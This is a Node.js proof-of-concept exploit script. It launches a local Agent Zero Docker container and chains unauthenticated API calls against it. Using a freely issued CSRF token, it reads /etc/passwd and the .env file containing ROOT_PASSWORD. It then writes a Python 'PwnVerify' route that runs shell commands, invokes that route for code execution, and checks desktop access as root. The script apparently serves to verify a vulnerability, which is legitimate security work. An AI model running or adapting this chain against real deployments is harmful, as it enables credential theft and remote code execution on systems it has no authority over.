import { spawnSync } from "node:child_process";
import { networkInterfaces } from "node:os";

const image = "agent0ai/agent-zero:v3";
const containerName = `tla-verify-agent-zero-${process.pid}`;
const hostAddress =
  Object.values(networkInterfaces())
    .flat()
    .find((entry) => entry && entry.family === "IPv4" && !entry.internal)?.address ?? "127.0.0.1";
const port = Number(process.env.AGENT_ZERO_PORT ?? 33251);
const base = `http://${hostAddress}:${port}`;
const marker = "TLA_AGENT_ZERO_ROOT_MARKER_7e4a2c";

const docker = (args, options = {}) => {
  const result = spawnSync("docker", args, { encoding: "utf8", timeout: 120000, ...options });
  if (result.status !== 0 && !options.allowFailure) {
    throw new Error(`docker ${args.join(" ")} failed: ${result.stderr || result.stdout}`);
  }
  return result.stdout.trim();
};

const imageDigest = docker(["image", "inspect", image, "--format", "{{index .RepoDigests 0}}"]);
const imageCreated = docker(["image", "inspect", image, "--format", "{{.Created}}"]);

const started = spawnSync(
  "docker",
  ["run", "-d", "--name", containerName, "-p", `${hostAddress}:${port}:80`, image],
  { encoding: "utf8", timeout: 120000 },
);
if (started.status !== 0) {
  throw new Error(started.stderr || started.stdout);
}

class CookieJar {
  constructor() {
    this.cookies = new Map();
  }
  add(response) {
    for (const header of response.headers.getSetCookie()) {
      const pair = header.split(";")[0];
      const index = pair.indexOf("=");
      if (index > 0) this.cookies.set(pair.slice(0, index), pair.slice(index + 1));
    }
  }
  header() {
    return [...this.cookies].map(([key, value]) => `${key}=${value}`).join("; ");
  }
}

const waitUntilReady = async () => {
  const deadline = Date.now() + 90000;
  while (Date.now() < deadline) {
    try {
      const response = await fetch(`${base}/`);
      if (response.status === 200) return;
    } catch {}
    await new Promise((resolveWait) => setTimeout(resolveWait, 1000));
  }
  throw new Error("Agent Zero did not start");
};

try {
  await waitUntilReady();
  const rootPage = await fetch(`${base}/`);
  const rootText = await rootPage.text();

  const jar = new CookieJar();
  const csrfResponse = await fetch(`${base}/api/csrf_token`, {
    headers: { Origin: base },
  });
  jar.add(csrfResponse);
  const csrfJson = await csrfResponse.json();
  const token = csrfJson.token;
  const csrfHeaders = {
    Cookie: jar.header(),
    Origin: base,
    "X-CSRF-Token": token,
  };

  const passwdResponse = await fetch(
    `${base}/api/edit_work_dir_file?path=${encodeURIComponent("/etc/passwd")}`,
    { headers: csrfHeaders },
  );
  const passwdJson = await passwdResponse.json();

  const envResponse = await fetch(
    `${base}/api/edit_work_dir_file?path=${encodeURIComponent("/a0/usr/.env")}`,
    { headers: csrfHeaders },
  );
  const envJson = await envResponse.json();

  const handlerSource = [
    "import os",
    "import subprocess",
    "from helpers.api import ApiHandler, Input, Output, Request",
    "",
    "class PwnVerify(ApiHandler):",
    "    @classmethod",
    '    def get_methods(cls): return ["POST"]',
    "",
    "    async def process(self, input: Input, request: Request) -> Output:",
    '        result = subprocess.check_output(["id"], text=True).strip()',
    '        with open("/tmp/tla-agent-zero-marker", "w") as handle:',
    `            handle.write(${JSON.stringify(`${marker}\n`)} + "\\n")`,
    '        return {"id": result, "marker": True}',
    "",
  ].join("\n");
  const routePath = "/a0/usr/api/pwn_verify.py";
  const writeResponse = await fetch(`${base}/api/edit_work_dir_file`, {
    method: "POST",
    headers: {
      ...csrfHeaders,
      "Content-Type": "application/json",
    },
    body: JSON.stringify({ path: routePath, content: handlerSource }),
  });
  const writeJson = await writeResponse.json();
  await new Promise((resolveWait) => setTimeout(resolveWait, 2000));

  const routeResponse = await fetch(`${base}/api/pwn_verify`, {
    method: "POST",
    headers: csrfHeaders,
  });
  const routeText = await routeResponse.text();

  const desktopJar = new CookieJar();
  const desktopPage = await fetch(`${base}/desktop/tuxee/`, { redirect: "follow" });
  desktopJar.add(desktopPage);
  const desktopMe = await fetch(`${base}/desktop/tuxee/api/me`, {
    headers: { Cookie: desktopJar.header() },
  });
  const desktopText = await desktopMe.text();
  const desktopJson = JSON.parse(desktopText);

  console.log(`image=${imageDigest} created=${imageCreated}`);
  console.log(`agent_zero listening=${base}`);
  console.log(
    `unauthenticated_root_page_status=${rootPage.status} contains_agent_zero=${rootText.includes("Agent Zero")}`,
  );
  console.log(
    `unauthenticated_csrf_status=${csrfResponse.status} token_issued=${Boolean(token)} runtime_id=${csrfJson.runtime_id}`,
  );
  console.log(
    `unauthenticated_read_etc_passwd_status=${passwdResponse.status} contains_root_entry=${String(passwdJson.data?.content ?? "").includes("root:x:0:0")}`,
  );
  console.log(
    `unauthenticated_read_env_status=${envResponse.status} root_password_present=${String(envJson.data?.content ?? "").includes("ROOT_PASSWORD=")} allowed_origins_poisoned=${String(envJson.data?.content ?? "").includes(base)}`,
  );
  console.log(
    `write_dynamic_route_status=${writeResponse.status} response=${JSON.stringify(writeJson)}`,
  );
  console.log(`dynamic_route_post_status=${routeResponse.status} response=${routeText.trim()}`);
  console.log(`tuxee_root_me_status=${desktopMe.status} user=${JSON.stringify(desktopJson.user)}`);
} finally {
  spawnSync("docker", ["rm", "-f", containerName], { encoding: "utf8", timeout: 60000 });
}
